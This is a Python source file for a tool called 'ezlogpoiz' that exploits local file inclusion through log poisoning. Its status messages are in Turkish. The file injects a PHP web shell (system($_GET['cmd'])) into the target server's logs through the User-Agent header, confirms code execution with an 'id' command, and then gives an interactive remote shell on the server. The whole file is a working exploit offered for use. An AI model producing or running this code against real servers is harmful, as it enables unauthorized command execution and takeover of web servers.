import requests
import argparse
import time

parser = argparse.ArgumentParser(description="ezlogpoiz")
parser.add_argument("--url", required=True)
parser.add_argument("-u", "--username")
parser.add_argument("-p", "--password")
parser.add_argument("-c", "--cookie")
args = parser.parse_args()

def banner():
    print(r"""
/$$$$$$$$ /$$$$$$$$ /$$        /$$$$$$   /$$$$$$  /$$$$$$$   /$$$$$$  /$$$$$$ /$$$$$$$$
| $$_____/|_____ $$ | $$       /$$__  $$ /$$__  $$| $$__  $$ /$$__  $$|_  $$_/|_____ $$ 
| $$           /$$/ | $$      | $$  \ $$| $$  \__/| $$  \ $$| $$  \ $$  | $$       /$$/ 
| $$$$$       /$$/  | $$      | $$  | $$| $$ /$$$$| $$$$$$$/| $$  | $$  | $$      /$$/  
| $$__/      /$$/   | $$      | $$  | $$| $$|_  $$| $$____/ | $$  | $$  | $$     /$$/   
| $$        /$$/    | $$      | $$  | $$| $$  \ $$| $$      | $$  | $$  | $$    /$$/    
| $$$$$$$$ /$$$$$$$$| $$$$$$$$|  $$$$$$/|  $$$$$$/| $$      |  $$$$$$/ /$$$$$$ /$$$$$$$$
|________/|________/|________/ \______/  \______/ |__/       \______/ |______/|________/
    """)
    print("       LFI Log Poisoning Tool | by ProBatu\n")

def poison():
    headers = {
        "User-Agent": "<?php echo 'EZSTART'; system($_GET['cmd']); echo 'EZEND'; ?>"
    }
    if args.cookie:
        headers["Cookie"] = args.cookie
    print("[*] Poison atılıyor...")
    try:
        response = requests.get(args.url, headers=headers)
        if response.status_code == 200:
            print("[+] Poison başarılı!")
        elif response.status_code == 403:
            print("[-] Erişim reddedildi (403)!")
            exit()
        elif response.status_code == 401:
            print("[-] Kimlik doğrulaması gerekiyor (401)!")
            exit()
        elif response.status_code == 404:
            print("[-] Sayfa bulunamadı (404)!")
            exit()
        elif response.status_code == 500:
            print("[-] Sunucu hatası (500)!")
            exit()
        else:
            print("[-] Bilinmeyen hata!")
            exit()
    except requests.exceptions.ConnectionError:
        print("[-] Bağlantı hatası!")
        exit()
    except requests.exceptions.Timeout:
        print("[-] Zaman aşımı!")
        exit()
    time.sleep(2)

def check():
    print("[*] Kontrol ediliyor...")
    if "?" in args.url:
        check_url = args.url + "&cmd=id"
    else:
        check_url = args.url + "?cmd=id"
    result = requests.get(check_url)
    if "EZSTART" in result.text or "uid=" in result.text:
        print("[+] ezlogpoiz çalışıyor! Shell hazır.")
    else:
        print("[-] Çalışmıyor, LFI URL'ini kontrol et.")
        exit()

def shell():
    while True:
        cmd = input("shell> ")
        if cmd == "exit":
            break
        if "?" in args.url:
            trigger_url = args.url + "&cmd=" + cmd
        else:
            trigger_url = args.url + "?cmd=" + cmd
        trigger = requests.get(trigger_url)
        if "EZSTART" in trigger.text:
            output = trigger.text.split("EZSTART")[1].split("EZEND")[0]
            print(output.strip())
        else:
            print("[-] Çıktı alınamadı")

if __name__ == "__main__":
    banner()
    poison()
    check()
    shell()

# MIT License - Copyright (c) 2026 Batuhan Başkurt
# github.com/BatuhanBaskurt/ezlogpoiz